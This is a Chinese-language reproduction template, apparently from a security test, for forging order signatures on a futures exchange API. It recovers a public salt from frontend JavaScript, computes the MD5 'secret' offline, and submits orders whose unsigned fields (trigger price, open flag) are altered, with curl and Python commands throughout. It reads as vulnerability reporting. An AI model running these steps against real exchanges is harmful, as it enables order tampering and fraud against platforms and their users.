# 下单签名伪造 / 字段未覆盖（复现模板）

## 0. 前置
- 能访问 <FUTURES_HOST>，公开前端 chunk 可匿名下载
- 一个自有会话的 exchange-token（普通用户即可）

## 1. 从前端还原签名规则（不要猜）
```bash
curl -sS 'https://<FUTURES_HOST>/' -o index.html
grep -oE 'fchunks/chunk-[A-Za-z0-9_.-]+\.js' index.html | sort -u   # 或从 script src 取
curl -sS 'https://<FUTURES_HOST>/<chunk.js>' -o chunk.js
grep -n 'getSubmitSecret\|secret' chunk.js
```
命中形态：
```js
A = "HJ@%*AZ_J";
c = {contractId, leverageLevel, positionType, price, side, type, volume};
c = h()(A + JSON.stringify(c));      // h = md5
```
即 `secret = md5(盐 + JSON.stringify(7 个字段))`，盐公开。

## 2. 离线复算
```python
import hashlib, json
SALT = "HJ@%*AZ_J"   # 以当次 chunk 现取为准
signed = {
    "contractId": "1", "leverageLevel": "5", "positionType": "1",
    "price": "73203.8", "side": "BUY", "type": "3", "volume": "1",
}
raw = SALT + json.dumps(signed, separators=(",", ":"))   # 全字符串、字段顺序与前端字面量一致
print(hashlib.md5(raw.encode()).hexdigest())
# 43019ff5c39bb01eeff80fece876402e
```
注意：JS `JSON.stringify` 对值类型（number vs string）与 key 插入顺序敏感，必须逐字段照前端对象的构造方式给值。

## 3. 发单并验证签名字段未被覆盖
```bash
curl -sS -X POST 'https://<FUTURES_HOST>/fe-co-api/order/order_create' \
  -H 'Content-Type: application/json' \
  -H 'exchange-token: <自有 exchange-token>' \
  -d '{"contractId":1,"positionType":1,"side":"BUY","leverageLevel":5,"price":"73203.8","volume":"1",
       "triggerPrice":"72810.5","open":"OPEN","type":3,"isCheckLiq":1,
       "secret":"43019ff5c39bb01eeff80fece876402e"}'
# 200 {"code":"0","msg":"成功","data":{"triggerIds":["625830"],"ids":[],"cancelIds":[]}}
```
`triggerPrice` / `open` / `isCheckLiq` 不在被签的 7 字段内，任意改动都不影响 secret 通过。

## 4. 判定
- 阳性：secret 由公开盐离线算出且被服务端接受（code=0、返回 triggerIds）。
- 强证据：对若干「已被服务端接受」的历史请求逐条离线复算，secret 逐字节一致（本例 6/6）。
- 影响边界：只证明下单完整性校验失效（关键字段可篡改）；未观察到余额/记账异常，不能写成可出金。

## 常见失败原因
- number/string 类型或字段顺序不一致 → secret 不匹配。
- 把未签字段也放进 JSON.stringify → secret 不匹配。
- 换了账号/环境后 secret 仍被拒 → 检查该环境是否额外要求 exchange-client 头，或签名算法已换版本（重取 chunk）。